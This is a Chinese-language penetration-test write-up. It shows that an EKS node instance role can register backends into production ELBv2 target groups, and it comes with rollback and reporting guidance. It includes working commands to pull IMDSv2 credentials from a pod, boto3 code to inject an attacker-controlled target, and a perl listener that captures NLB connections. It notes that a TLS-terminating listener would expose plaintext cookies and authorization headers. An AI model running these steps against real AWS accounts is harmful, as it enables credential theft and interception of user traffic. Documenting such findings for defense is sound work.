# AWS EKS 节点实例角色 → ELBv2 RegisterTargets 放行：生产 NLB 后端可注入（含数据面实证与回滚）

> 归档合并自 task#36 的两轮实测：finding 878（幂等探针证明写权限）+ finding 887（真实注册自控后端，数据面回连自证，已完整回滚）。
> 文中账号 ID、角色名、域名、目标组名、IP 均已脱敏为占位符，技术模式保留可直接复现。
> 相关条目：`aws-imdsv2-instance-role-creds-sts-verify-account-topology-r`（取凭据+测绘）、`eks-node-instance-role-ec2-ebs-eni-write-surface-dryrun`（EC2 写面 DryRun 矩阵）、`eks-node-role-eni-selfcreate-hotattach-crossvpc-ecr-pull`（自建 ENI 横向）。

## 0. 结论先看

- 节点实例角色对**真实生产目标组**的 `elbv2:RegisterTargets` 返回 200，即 **Allowed**，不是「资源不存在」造成的假象。
- 更进一步：把自控端点注册进生产**内部** NLB 的 ip 型目标组后，30s 内该 NLB 两个 AZ 的 ENI 实际向该端点发起 20 次 TCP 连接 —— 「任意后端可被注入生产负载均衡并被真实寻址」已实证，而不仅是权限层面。
- 同一权限指向 **TLS 终止型 443 监听** 时，注入后约 1/N 新连接会落到验证者，且因为 TLS 已在 NLB 终止，验证者直接看到**明文** Cookie / Authorization / 请求体。
- 全过程可回滚：`DeregisterTargets` → 200，目标转 draining（deregistration_delay=300s），回读与基线逐条一致，全账号 LB/TG/Listener/ENI 计数不变。

## 1. 前置条件

1. 已在 EKS 节点上的某个 Pod 内拿到命令执行（本环境经网关 Pod 的残留执行路由下发命令）。
2. Pod 可达 `169.254.169.254`，IMDSv2 token 可拿（未被 hop-limit 封堵）。
3. 节点实例角色具备 `elbv2:RegisterTargets`（典型附带 `DescribeTargetGroups` / `DescribeListeners` / `DescribeTargetHealth` / `DescribeLoadBalancers` 只读，以及 `DeregisterTargets` 以便回滚）。
4. 目标组为 **ip 型** 且与自控端点 **同 VPC**（跨 VPC ip 目标注册会失败）。
5. 集群/NLB 后端安全组对目标端口段放行（本例集群 SG 已对 NLB 后端 SG 放行 8080-15021）。
6. 执行机能直连 AWS 控制面（本机若有 TUN/系统代理必须先关或 `trust_env=False`，否则 SigV4 连接会失败）。

## 2. Step 1 — Pod 内取 IMDSv2 临时凭据

```bash
# 在 Pod 内执行；pod 常无 curl，可用 perl IO::Socket::INET 或 bash /dev/tcp 手搓 HTTP
TOK=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
      -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
ROLE=$(curl -s -H "X-aws-ec2-metadata-token: $TOK" \
      http://169.254.169.254/latest/meta-data/iam/security-credentials/)
curl -s -H "X-aws-ec2-metadata-token: $TOK" \
      http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE
```

回显形如：

```json
{"Code":"Success","AccessKeyId":"ASIA...","SecretAccessKey":"...",
 "Token":"...","Expiration":"2026-11-19T23:47:35Z"}
```

## 3. Step 2 — STS 验活（判「是不是节点角色」）

```python
import boto3
sts = boto3.client("sts", region_name="<REGION>")
print(sts.get_caller_identity())
# 期望 Arn=arn:aws:sts::<ACCOUNT>:assumed-role/eksctl-<cluster>-nodegroup-...-NodeInstanceRole-<hash>/i-<instance-id>
```

`Arn` 里是 `assumed-role/...NodeInstanceRole.../i-xxxx` 即确认是 EKS **节点实例角色**，不是 IRSA Pod 角色。临时凭据 Expiration 通常 ~6h。

## 4. Step 3 — 只读测绘 + 建立基线（关键：判断有没有「试验田」）

```python
import boto3
elb = boto3.client("elbv2", region_name="<REGION>")

lbs = elb.describe_load_balancers()["LoadBalancers"]
tgs = elb.describe_target_groups()["TargetGroups"]
base = {}
for tg in tgs:
    h = elb.describe_target_health(TargetGroupArn=tg["TargetGroupArn"])["TargetHealthDescriptions"]
    base[tg["TargetGroupArn"]] = sorted(
        (d["Target"]["Id"], d["Target"]["Port"], d["TargetHealth"]["State"]) for d in h)

for lb in lbs:
    print(lb["LoadBalancerName"], lb["Scheme"], lb["Type"], lb["DNSName"])
    for l in elb.describe_listeners(LoadBalancerArn=lb["LoadBalancerArn"])["Listeners"]:
        for a in l["DefaultActions"]:
            print("  ", l["Port"], l["Protocol"], a.get("TargetGroupArn") or a.get("ForwardConfig"))
for tg in tgs:
    print(tg["TargetGroupName"], tg["TargetType"], tg["VpcId"], tg["LoadBalancerArns"])
```

判读要点：

- `TargetType=ip` 只接受 IP，`instance` 只接受 `i-xxx`（写错报 `InvalidTarget`，别误读成权限拒绝）。
- 找出 `Scheme=internet-facing` / `internal`、`Type=network`、`Protocol=TLS` 的监听 → 其 `DefaultActions[].TargetGroupArn` 就是可截获明文的生产入口。
- **判断有无零流量试验田**：本例 6 LB / 10 TG / 11 Listener，10/10 TG 均被监听器引用 → 没有「挂不上流量」的空组，任何注入都会承接到真实流量。此时只能选**流量最低的内部 status/metrics 端口**（本例 istio status 15021）做试验田。
- 记全账号计数（LB/TG/Listener/ENI）作为「零残留」的硬证据。

## 5. Step 4 — 先验证「能回滚」，再动手

找一个**当前不在该目标组**里的目标，对它执行 deregister（幂等 no-op）：

```python
r = elb.deregister_targets(
    TargetGroupArn="<TG_ARN>",
    Targets=[{"Id": "<SELF_IP>", "Port": <SELF_PORT>}])
print(r["ResponseMetadata"]["HTTPStatusCode"])   # 期望 200
```

- 200 → `DeregisterTargets` 已授权，注入可逆，可以继续。
- `AccessDenied` → **停止**：只能做零变更幂等探针（见 §9）。

## 6. Step 5 — 注入自控后端（真实变更）

```python
r = elb.register_targets(
    TargetGroupArn="<TG_ARN>",                       # 必须是 Describe 出来的真实 ARN
    Targets=[{"Id": "<SELF_IP>", "Port": <SELF_PORT>}])
print(r["ResponseMetadata"]["HTTPStatusCode"], r["ResponseMetadata"]["RequestId"])
# 期望 200，RequestId 留证

h = elb.describe_target_health(TargetGroupArn="<TG_ARN>")
print([d for d in h["TargetHealthDescriptions"] if d["Target"]["Id"] == "<SELF_IP>"])
# 期望 t+4s 内出现 {State: "initial", Reason: "Elb.InitialHealthChecking"}
```

判据：`200` + 目标出现在 `DescribeTargetHealth` 且状态 `initial` = **注册确实生效**（不是被静默忽略）。

## 7. Step 6 — 数据面自证（证明 NLB 真的把连接送来）

在自控端点（Pod 内即可，用 perl / python / nc 均可）监听该端口并记录每条连接的来源 IP 与字节数：

```bash
# Pod 内极简 TCP 接收端（无 python 时用 perl IO::Socket::INET）
perl -MIO::Socket::INET -e '
  $s=IO::Socket::INET->new(LocalAddr=>"0.0.0.0",LocalPort=><SELF_PORT>,Listen=>50,Reuse=>1) or die $!;
  while($c=$s->accept){ $p=$c->peerhost.":".$c->peerport; $n=0;
    while(sysread($c,$b,4096)){$n+=length($b)}
    printf "%s CONN %s bytes=%d\n", scalar(gmtime)."Z", $p, $n; close $c }'
```

本例回显（约 25s 内 20 条）：

```
18:14:56Z CONN 10.2.150.130:57276 bytes=0
18:14:56Z CONN 10.2.136.26:33242  bytes=0
...
18:15:21Z CONN ... (共 20 次)
```

判读：来源正是该内部 NLB **两个 AZ 的 ENI**，每 ~3s 一次 TCP 健康检查、0 字节业务数据 —— 即 NLB 已把该端点纳入后端集并真实寻址。若换成 443 TLS 终止监听，同样机制下新连接会按权重分流，且业务数据是**明文**。

## 8. Step 7 — 立即回滚 + 基线核对

```python
elb.deregister_targets(TargetGroupArn="<TG_ARN>",
                       Targets=[{"Id": "<SELF_IP>", "Port": <SELF_PORT>}])   # 200
# deregistration_delay 通常 300s，等足再回读
elb.register_targets  # 不要重复调用
```

```python
diff = {}
for tg in elb.describe_target_groups()["TargetGroups"]:
    arn = tg["TargetGroupArn"]
    h = elb.describe_target_health(TargetGroupArn=arn)["TargetHealthDescriptions"]
    now = sorted((d["Target"]["Id"], d["Target"]["Port"], d["TargetHealth"]["State"]) for d in h)
    if now != base[arn]:
        diff[arn] = {"before": base[arn], "after": now}
print("diff =", diff)      # 必须为空
print(len(elb.describe_load_balancers()["LoadBalancers"]),
      len(elb.describe_target_groups()["TargetGroups"]))   # 与基线计数一致
```

`diff={}` + 计数不变 → 判定「零残留、无业务影响」。本例 18:21:28Z（注入后约 6 分钟、delay 到期）回读与基线逐条一致，`BASELINE_EQUAL True`。

## 9. 零变更替代方案（只要权限结论，不要实证时首选）

把「原本已在组内且 healthy」的目标**原样重注册**一次：200 且响应体为空 `<RegisterTargetsResponse/>` 即证明权限，不产生任何状态变化。

| 回显 | 含义 |
|---|---|
| 200 + 空响应体 | **权限放行**，本次幂等无变更 |
| 200 但响应里出现 `<Targets>` 条目 | 该目标此前不在组内 → 已产生真实变更，立刻回滚 |
| `AccessDenied` / `UnauthorizedOperation` | 权限未放行，结论不成立 |
| `TargetGroupNotFound` / `LoadBalancerNotFound` | Arn 写错或 region 不对，**不是权限结论** |
| `InvalidTarget` | ip/instance 类型写错，或端口不在 TG 允许范围 |

## 10. 阴性对照（界定权限边界）

- `elbv2:ModifyListener`（假 ARN）→ `ListenerNotFound`
- `elbv2:CreateListener`（假 LB）→ `LoadBalancerNotFound`
- `elbv2:CreateTargetGroup` / `DeleteLoadBalancer` → `AccessDenied`
- `iam:GetRole` / `ListRolePolicies` / `SimulatePrincipalPolicy` → 全 `AccessDenied`（**无法枚举授权，只能逐 API 实测**）

结论：该角色不是「ELB 全权」，而是「Describe* + RegisterTargets/DeregisterTargets」这一条危险组合，必须逐入口探测。

## 11. 常见失败原因

1. **region 用错**：节点在 A region，控制面打到 B region → 一律 NotFound，被误判成「无权限」。
2. **代理**：本机 TUN/企业代理使 boto3 签名失败，表现为 `EndpointConnectionError`/`SSLError`；先 `unset *_proxy`。
3. **目标类型不匹配**：ip 型 TG 传 `i-xxx` 必 `InvalidTarget`。
4. **把「资源不存在」当权限结论**：本类最容易出的假阴性/假阳性，必须用 Describe 拿到的真实 ARN 打一次。
5. **跨 VPC**：ip 目标必须与 TG 同 VPC；位于另一 VPC 的自控地址注册会失败（本例 im VPC 的服务即因此不可用）。
6. **选错目标组**：`instance` 型且 0 目标时，流量会打节点**主机**端口，Pod 内没有主机监听面 → 收不到任何连接，会误判「注入无效」。
7. **没等够回滚时间**：deregistration_delay 默认 300s，提前回读会看到 draining 状态，被误当成残留。

## 12. 定级与报告口径

- 实质：**垂直权限边界失效 + 生产入口流量可被第三方后端注入**。机密性 = 用户 Cookie/会话/业务数据（TLS 已在 LB 终止）；完整性/可用性 = 流量替换、后端顶替或黑洞 DoS。
- 参照 High/Critical，报告写「持有低权节点身份的主体可非预期写入生产负载均衡后端集合，并已验证该后端会被真实寻址、可接收 LB 终止 TLS 后的明文请求」。
- 已验证链路（建/选端点 → 注册 → 数据面回连 → 回滚核对）比仅「权限过大」更有说服力，但必须附上回滚证据与「未捕获真实会话」的说明。